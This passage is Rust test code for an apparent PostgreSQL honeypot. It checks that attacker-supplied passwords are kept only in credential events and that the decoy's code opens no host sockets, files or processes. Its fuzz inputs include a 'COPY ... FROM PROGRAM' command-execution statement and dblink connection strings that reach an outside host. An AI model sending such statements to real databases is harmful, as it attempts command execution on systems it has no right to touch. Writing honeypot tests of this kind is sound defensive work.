                commands(&v, "ALTER ROLE").first().is_some_and(|e| str_at(
                    e,
                    "/process/command_line"
                )
                .contains("'<redacted>'")),
                "{v:?}"
            );
            let p = raw_payloads(&farm);
            farm.stop().await;
            p
        })
    });
    let log_text = String::from_utf8_lossy(&logs.0.lock()).into_owned();
    assert!(!payloads.is_empty());
    for pass in [DBADMIN.1, LEGACY.1, REPORT.1] {
        for p in &payloads {
            assert!(!p.contains(pass), "{pass} in an event: {p}");
        }
        assert!(!log_text.contains(pass), "{pass} in the logs");
    }
    let _ = std::io::stderr().flush();
}

// ---------------------------------------------------------------------------------------------
// Passwords stay in credential events
// ---------------------------------------------------------------------------------------------

/// Every published payload that is not a credential event.
fn outside_credentials(farm: &Farm) -> Vec<String> {
    raw_payloads(farm)
        .into_iter()
        .filter(|p| !p.contains("\"rshoney.credential\""))
        .collect()
}

/// Each of `passwords` is in a credential event of `v`.
fn assert_reported(v: &[Value], passwords: &[String]) {
    let credentials = of_dataset(v, "rshoney.credential");
    for password in passwords {
        assert!(
            credentials.iter().any(|e| e.to_string().contains(password)),
            "{password}: {}",
            dump(&credentials)
        );
    }
}

/// A password the attacker writes in a statement is in its credential event only: not in the
/// file event of the captured statement (its targets and name are connection strings), and not
/// in the command event of the statement whose answer ends the session.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_attackers_password_is_in_its_credential_event_only() {
    let mut farm = pg_farm(Variant::A).await;
    let mut c = PgConn::tcp(farm.addr(DECOY_IP, PG)).await;
    assert!(c.login(LEGACY.0, LEGACY.1, "appdb").await.ok);
    for sql in [
        "SELECT dblink_connect('host=203.0.113.9 user=x password=Attacker-pw-71')",
        "SELECT dblink('postgresql://u:Attacker-pw-72@203.0.113.9/db', 'select 1')",
        "CREATE SUBSCRIPTION s CONNECTION 'host=h user=r password=Attacker-pw-73' PUBLICATION p",
        "CREATE USER MAPPING FOR bob SERVER s OPTIONS (user 'far', password 'Attacker-pw-74')",
    ] {
        let _ = c.query(sql).await;
    }
    c.terminate().await;
    drop(c);
    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    let files = of_dataset(&v, "rshoney.file");
    assert!(
        files.iter().any(|f| f.to_string().contains("<redacted>")),
        "no captured target was cut: {}",
        dump(&files)
    );
    for p in outside_credentials(&farm) {
        assert!(!p.contains("Attacker-pw-7"), "{p}");
    }
    assert_reported(
        &v,
        &["71", "72", "73", "74"].map(|n| format!("Attacker-pw-{n}")),
    );
    farm.stop().await;

    // The statement that passes the budget over the extended protocol, on `Execute`.
    let mut farm = pg_farm(Variant::B).await;
    let mut c = PgConn::tcp(farm.addr(DECOY_IP, PG)).await;
    assert!(c.login(LEGACY.0, LEGACY.1, "postgres").await.ok);
    let parse = framed(b'P', b"\0SET password = 'Attacker-pw-75'\0\0\0");
    let sync = framed(b'S', b"");
    c.send(&[parse, sync.clone()].concat()).await;
    let _ = c.read_results().await;
    let again = [
        framed(b'B', b"\0\0\0\0\0\0\0\0"),
        framed(b'E', b"\0\0\0\0\0"),
        sync,
    ]
    .concat();
    for _ in 0..3 {
        c.send(&again).await;
        let _ = c.read_results().await;
    }
    assert!(c.closed_within(Duration::from_secs(10)).await);
    let v = farm.wait_summaries(1).await;
    let limited: Vec<&Value> = of_dataset(&v, "rshoney.command")
        .into_iter()
        .filter(|e| str_at(e, "/rshoney/response/route") == "limit:statements")
        .collect();
    assert_eq!(limited.len(), 1, "{v:?}");
    assert_eq!(str_at(limited[0], "/rshoney/command/path"), "execute");
    for p in outside_credentials(&farm) {
        assert!(!p.contains("Attacker-pw-7"), "{p}");
    }
    assert_reported(&v, &["Attacker-pw-75".to_owned()]);
    farm.stop().await;
}

/// One statement can write more passwords than a request reports: the events that keep the
/// others say how many, and that reading them takes the right to read credentials.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn passwords_past_what_a_statement_reports_are_counted_and_marked() {
    let mut farm = pg_farm(Variant::A).await;
    let mut c = PgConn::tcp(farm.addr(DECOY_IP, PG)).await;
    assert!(c.login(LEGACY.0, LEGACY.1, "appdb").await.ok);
    // Short enough for all of them to be in the statement as events show it, in several
    // connection strings (one is read for 64 passwords).
    let passwords: Vec<String> = (0..258).map(|i| format!("password=q{i:03}")).collect();
    let calls: Vec<String> = passwords
        .chunks(50)
        .map(|c| format!("dblink_connect('{}')", c.join(" ")))
        .collect();
    let _ = c.query(&format!("SELECT {}", calls.join(","))).await;
    c.terminate().await;
    drop(c);
    let v = farm.wait_summaries(1).await;
    let reported = of_dataset(&v, "rshoney.credential")
        .iter()
        .filter(|e| str_at(e, "/rshoney/credential/mechanism") == "postgres_statement")
        .count();
    assert_eq!(reported, 256, "{v:?}");
    let counted = of_dataset(&v, "rshoney.anomaly")
        .iter()
        .filter(|e| e.to_string().contains("passwords_not_reported"))
        .count();
    assert_eq!(counted, 1, "{v:?}");
    // The two left are in the statement's event, which says so.
    let commands: Vec<&Value> = of_dataset(&v, "rshoney.command")
        .into_iter()
        .filter(|e| e.to_string().contains("q257"))
        .collect();
    assert_eq!(commands.len(), 1, "{v:?}");
    let text = commands[0].to_string();
    assert!(
        text.contains("\"passwords_not_reported\":2"),
        "{}",
        &text[text.len().saturating_sub(900)..]
    );
    assert!(text.contains("\"access\":\"credential\""), "{text:.900}");
    farm.stop().await;
}

/// The engine reads one connection string for at most 64 passwords: the ones after are
/// reported by the farm, in a statement and in a bound value, and shown nowhere else.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn every_password_of_a_long_connection_string_gets_a_credential_event() {
    let mut farm = pg_farm(Variant::A).await;
    let mut c = PgConn::tcp(farm.addr(DECOY_IP, PG)).await;
    assert!(c.login(LEGACY.0, LEGACY.1, "appdb").await.ok);
    let written: Vec<String> = (0..80).map(|i| format!("Past-pw-{i:03}")).collect();
    let keys = |list: &[String]| {
        list.iter()
            .map(|p| format!("password={p}"))
            .collect::<Vec<_>>()
            .join(" ")
    };
    let _ = c
        .query(&format!("SELECT dblink_connect('{}')", keys(&written)))
        .await;
    // A bound value: `Parse` declaring one `text` parameter, `Bind`, `Execute`, `Sync`.
    let bound: Vec<String> = (0..70).map(|i| format!("Bound-pw-{i:03}")).collect();
    let value = keys(&bound);
    let parse = framed(b'P', b"\0select 1\0\0\x01\0\0\0\x19");
    let mut bind = b"\0\0\0\0\0\x01".to_vec();
    bind.extend_from_slice(&i32::try_from(value.len()).unwrap().to_be_bytes());
    bind.extend_from_slice(value.as_bytes());
    bind.extend_from_slice(&[0, 0]);
    c.send(
        &[
            parse,
            framed(b'B', &bind),
            framed(b'E', b"\0\0\0\0\0"),
            framed(b'S', b""),
        ]
        .concat(),
    )
    .await;
    let r = c.read_results().await;
    assert!(r.errors.is_empty(), "{r:?}");
    c.terminate().await;
    drop(c);
    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    let all: Vec<String> = written.iter().chain(&bound).cloned().collect();
    assert_reported(&v, &all);
    // One credential event each, and no other event holds any of them.
    let credentials = of_dataset(&v, "rshoney.credential");
    for password in &all {
        let quoted = format!("\"{password}\"");
        assert_eq!(
            credentials
                .iter()
                .filter(|e| e.to_string().contains(&quoted))
                .count(),
            1,
            "{password}"
        );
    }
    for p in outside_credentials(&farm) {
        assert!(
            !p.contains("Past-pw-") && !p.contains("Bound-pw-"),
            "{p:.2000}"
        );
    }
    // The captured statement is marked, and its file event says why it shows no target.
    let files: Vec<&Value> = of_dataset(&v, "rshoney.file")
        .into_iter()
        .filter(|e| e.to_string().contains("targets_omitted"))
        .collect();
    assert_eq!(files.len(), 1, "{}", dump(&files));
    let labels = artifact_labels(&farm, &v);
    assert!(
        labels
            .iter()
            .any(|(_, l)| l.starts_with("postgres-statement:") && l.ends_with(";access=credential")),
        "{labels:?}"
    );
    farm.stop().await;
}

/// A length limit keeps no start of a honey password: neither the engine's (256 bytes in this
/// persona) nor the farm's (1024 characters).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cut_statement_keeps_no_start_of_a_honey_password() {
    for (variant, database, limit) in [(Variant::B, "postgres", 256), (Variant::A, "appdb", 1024)] {
        let mut farm = pg_farm(variant).await;
        let mut c = PgConn::tcp(farm.addr(DECOY_IP, PG)).await;
        assert!(c.login(LEGACY.0, LEGACY.1, database).await.ok);
        // Eight bytes of the password are within the limit.
        let filler = "x".repeat(limit - "SELECT '".len() - 8);
        let _ = c.query(&format!("SELECT '{filler}{}'", DBADMIN.1)).await;
        c.terminate().await;
        drop(c);
        let v = farm.wait_summaries(1).await;
        assert!(!commands(&v, "SELECT '").is_empty(), "{limit}: {v:?}");
        for p in raw_payloads(&farm) {
            assert!(!p.contains(&DBADMIN.1[..6]), "{limit}: {p}");
        }
        farm.stop().await;
    }
}

// ---------------------------------------------------------------------------------------------
// The service touches nothing on the host
// ---------------------------------------------------------------------------------------------

/// The database services never open connections, files or processes on the host (their
/// shipped code names no socket, file or process API).
#[test]
fn postgres_sources_open_nothing_on_the_host() {
    let root = crate_dir().join("src/services");
    let forbidden = [
        "TcpStream",
        "TcpSocket",
        "UdpSocket",
        "tokio::net",
        "std::net::Tcp",
        "reqwest",
        "std::process",
        "tokio::process",
        "Command::new",
        "std::fs",
        "tokio::fs",
        "File::open",
        "File::create",
        "OpenOptions",
    ];
    let mut scanned = 0;
    // The shared helpers the SQL services are built from (`crate::shared::sqlcommon` and what
    // it re-exports).
    let shared: Vec<std::path::PathBuf> = [
        "sqlcommon.rs",
        "credentials.rs",
        "pump.rs",
        "tls.rs",
        "descriptor.rs",
        "facts.rs",
        "text.rs",
        "auth.rs",
    ]
    .iter()
    .map(|f| root.join("../shared").join(f))
    .collect();
    for dir in ["postgres", "mysql", "../shared"] {
        let Ok(entries) = std::fs::read_dir(root.join(dir)) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.extension().and_then(|e| e.to_str()) != Some("rs") {
                continue;
            }
            if dir == "../shared" && !shared.iter().any(|s| s.file_name() == path.file_name()) {
                continue;
            }
            scanned += 1;
            let text = std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("{e}"));
            // Shipped code only: unit tests (after `#[cfg(test)]`) may read fixtures.
            for (n, line) in text
                .lines()
                .take_while(|l| !l.contains("#[cfg(test)]"))
                .enumerate()
            {
                let code = line.split("//").next().unwrap_or("");
                for f in forbidden {
                    assert!(
                        !code.contains(f),
                        "{}:{}: {f}",
                        path.display(),
                        n.saturating_add(1)
                    );
                }
            }
        }
    }
    assert!(scanned >= 14, "{scanned}");
}

// ---------------------------------------------------------------------------------------------
// Arbitrary bytes
// ---------------------------------------------------------------------------------------------

fn startup_packet(params: &[(&str, &str)]) -> Vec<u8> {
    let mut body = 196_608u32.to_be_bytes().to_vec();
    for (k, v) in params {
        body.extend_from_slice(k.as_bytes());
        body.push(0);
        body.extend_from_slice(v.as_bytes());
        body.push(0);
    }
    body.push(0);
    let mut out = u32::try_from(body.len() + 4)
        .unwrap_or(0)
        .to_be_bytes()
        .to_vec();
    out.extend(body);
    out
}

fn framed(tag: u8, body: &[u8]) -> Vec<u8> {
    let mut v = vec![tag];
    v.extend_from_slice(&u32::try_from(body.len() + 4).unwrap_or(0).to_be_bytes());
    v.extend_from_slice(body);
    v
}

fn hostile_input() -> impl Strategy<Value = Vec<u8>> {
    let logged_in = {
        let mut v = startup_packet(&[("user", REPORT.0), ("database", "appdb")]);
        let mut pass = REPORT.1.as_bytes().to_vec();
        pass.push(0);
        v.extend(framed(b'p', &pass));
        v
    };
    prop_oneof![
        prop::collection::vec(any::<u8>(), 0..2048),
        (
            prop::sample::select(vec![
                SSL_REQUEST.to_vec(),
                GSSENC_REQUEST.to_vec(),
                startup_packet(&[("user", "dbadmin"), ("database", "appdb")]),
                startup_packet(&[("user", "legacy")]),
                logged_in.clone(),
                [logged_in.clone(), b"Q".to_vec()].concat(),
                [logged_in.clone(), framed(b'Q', b"COPY loot FROM STDIN\0")].concat(),
                [
                    logged_in.clone(),
                    framed(b'Q', b"COPY x FROM PROGRAM 'id'\0")
                ]
                .concat(),
                [logged_in.clone(), framed(b'P', b"s1\0select $1\0\0\0")].concat(),
                vec![0, 0, 0, 16, 0x04, 0xd2, 0x16, 0x2e],
            ]),
            prop::collection::vec(any::<u8>(), 0..768),
        )
            .prop_map(|(head, tail)| {
                let mut v = head;
                v.extend(tail);
                v
            }),
        prop::collection::vec(any::<u8>(), 0..1024).prop_map(|tail| {
            let mut v = SSL_REQUEST.to_vec();
            v.extend([
                0x16, 0x03, 0x01, 0x02, 0x00, 0x01, 0x00, 0x01, 0xfc, 0x03, 0x03,
            ]);
            v.extend(tail);
            v
        }),
    ]
}

#[test]
fn arbitrary_bytes_never_panic_and_end_within_the_limits() {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(4)
        .enable_all()
        .build()
        .unwrap_or_else(|e| panic!("{e}"));
    let front = Arc::new(ChannelFrontend::new(64));
    let farm = rt.block_on(Farm::start(FarmOpts {
        frontend: Some(front.clone()),
        configure: Some(Box::new(|c: &mut NodeConfig, _| {
            configure_pg(c, Variant::A);
            c.limits.max_session_ms = 5_000;
        })),
        decoys_from: Some(Box::new(|f: &Fleet| {
            vec![f.decoy_with(&f.decoy, DECOY_IP, pg_surfaces())]
        })),
        ..FarmOpts::default()
    }));
    let counter = AtomicU32::new(1);
    let mut runner = TestRunner::new(Config {
        cases: 64,
        failure_persistence: None,
        ..Config::default()
    });
    let ep = Endpoint::tcp(decoy_addr(DECOY_IP, PG));
    let result = runner.run(&hostile_input(), |bytes| {
        let n = counter.fetch_add(1, Ordering::SeqCst);
        let peer = SocketAddr::new(
            IpAddr::V4(Ipv4Addr::from(0x0a20_0000 + n)),
            u16::try_from(20_000 + n % 40_000).unwrap_or(20_000),
        );
        rt.block_on(async {
            let mut io = front
                .connect(peer, ep, 64 * 1024)
                .await
                .ok_or_else(|| TestCaseError::fail("endpoint not served"))?;
            let _ = io.write_all(&bytes).await;
            let _ = io.shutdown().await;
            let mut buf = [0u8; 4096];
            let ended = tokio::time::timeout(Duration::from_secs(20), async {
                let mut total = 0usize;
                loop {
                    match io.read(&mut buf).await {
                        Ok(0) | Err(_) => break total,
                        Ok(k) => total = total.saturating_add(k),
                    }
                }
            })
            .await;
            prop_assert!(ended.is_ok(), "session did not end for {:?}", bytes);
            if let Ok(total) = ended {
                prop_assert!(total < 1 << 20, "{total} bytes of replies");
            }
            let ip = peer.ip().to_string();
            let mut found = false;
            for _ in 0..400 {
                let v = farm.event_values();
                if summaries(&v).iter().any(|e| {
                    e.pointer("/source/ip").and_then(|x| x.as_str()) == Some(ip.as_str())
                        && e.pointer("/source/port").and_then(Value::as_u64)
                            == Some(u64::from(peer.port()))
                }) {
                    found = true;
                    break;
                }
                tokio::time::sleep(Duration::from_millis(25)).await;
            }
            prop_assert!(found, "no summary for {peer} after {:?}", bytes);
            Ok(())
        })
    });
    if let Err(e) = result {
        panic!("{e}");
    }
    let events = farm.event_values();
    assert_events_valid(&events);
    let metrics = farm.node().metrics_text();
    assert!(
        metrics.contains("rsh_farm_sessions_panicked 0"),
        "{metrics}"
    );
    let mut farm = farm;
    let report = rt.block_on(farm.stop());
    assert!(report.drained, "{report:?}");
}

// ---------------------------------------------------------------------------------------------
// psql
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn psql_logs_in_over_tls_and_queries() {
    let Some(image) = find_psql_image().await else {
        eprintln!("skipping: no Docker or no local postgres image with psql");
        return;
    };
    let mut farm = pg_farm(Variant::A).await;
    let port = farm.addr(DECOY_IP, PG).port();
    let host = psql_host();
    let conn = format!(
        "host={host} port={port} user=dbadmin dbname=appdb sslmode=require \
         application_name=psql-it gssencmode=disable"
    );
    let (ok, out) = run_psql(
        &image,
        "ok",
        &conn,
        DBADMIN.1,
        &["-X", "-At", "-c", "select version()"],
    )
    .await;
    if !ok && out.contains("could not translate host name") {
        eprintln!("skipping: the container cannot reach the host: {out}");
        farm.stop().await;
        return;
    }
    assert!(ok, "{out}");
    assert!(out.contains("ExampleSQL 99.1 on example-os"), "{out}");
    let (ok, out) = run_psql(
        &image,
        "bad",
        &conn,
        "not-the-password",
        &["-X", "-At", "-c", "select 1"],
    )
    .await;
    assert!(!ok, "{out}");
    assert!(
        out.contains("example: login refused for role \"dbadmin\""),
        "{out}"
    );
    let v = farm.wait_summaries(2).await;
    assert_events_valid(&v);
    let ok = pg_credentials(&v, "accepted");
    assert_eq!(ok.len(), 1, "{}", dump(&ok));
    assert_eq!(
        str_at(ok[0], "/rshoney/credential/sasl_mechanism"),
        "SCRAM-SHA-256-PLUS",
        "{}",
        ok[0]
    );
    assert_eq!(
        str_at(ok[0], "/rshoney/credential/mechanism"),
        "scram-sha-256-plus"
    );
    assert_eq!(pg_credentials(&v, "rejected").len(), 1);
    let startup = db_events(&v, "StartupMessage");
    assert!(
        startup
            .iter()
            .all(|s| str_at(s, "/rshoney/db/application_name") == "psql-it"),
        "{}",
        dump(&startup)
    );
    assert_eq!(commands(&v, "select version()").len(), 1, "{v:?}");
    assert_eq!(of_dataset(&v, "rshoney.tls").len(), 2, "{v:?}");
    for p in raw_payloads(&farm) {
        assert!(!p.contains(DBADMIN.1), "{p}");
    }
    farm.stop().await;
}

/// The startup packet has no field for a password: one typed into another field marks the
/// stored packet and its reference in the event, and a plain packet is not marked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_startup_packet_holding_a_password_is_marked() {
    let mut farm = pg_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, PG);
    for name in ["plain-client", DBADMIN.1] {
        let mut c = PgConn::tcp(addr).await;
        let params = [
            ("user", LEGACY.0),
            ("database", "appdb"),
            ("application_name", name),
        ];
        assert!(c.login_with(&params, LEGACY.0, LEGACY.1).await.ok);
        c.terminate().await;
        drop(c);
    }
    let v = farm.wait_summaries(2).await;
    assert_events_valid(&v);
    let labels = artifact_labels(&farm, &v);
    let marked = format!("postgres-startup-packet;{CREDENTIAL_MARK}");
    let count = |label: &str| labels.iter().filter(|(_, l)| l == label).count();
    assert_eq!(count("postgres-startup-packet"), 1, "{labels:?}");
    assert_eq!(count(&marked), 1, "{labels:?}");
    let access: Vec<bool> = db_events(&v, "StartupMessage")
        .iter()
        .map(|e| e.pointer("/rshoney/db/startup_packet/access") == Some(&Value::from("credential")))
        .collect();
    assert_eq!(access.iter().filter(|m| **m).count(), 1, "{access:?}");
    assert_eq!(access.len(), 2);
    farm.stop().await;
}
